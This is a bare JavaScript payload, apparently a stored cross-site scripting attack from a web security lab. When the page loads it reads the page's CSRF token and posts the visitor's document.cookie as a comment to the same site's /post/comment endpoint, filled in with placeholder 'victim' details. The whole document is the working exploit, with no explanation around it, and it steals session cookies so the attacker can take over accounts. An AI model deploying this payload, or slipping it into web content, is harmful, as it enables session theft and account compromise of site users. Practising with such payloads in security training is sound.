<script>
window.addEventListener('DOMContentLoaded', function () {
  var csrf = document.getElementsByName('csrf')[0].value;
  var data = new FormData();

  data.append('csrf', csrf);
  data.append('postId', '5');
  data.append('comment', document.cookie);
  data.append('name', 'victim');
  data.append('email', 'victim@example.com');
  data.append('website', 'http://example.com');

  fetch('/post/comment', {
    method: 'POST',
    mode: 'no-cors',
    body: data
  });
});
</script>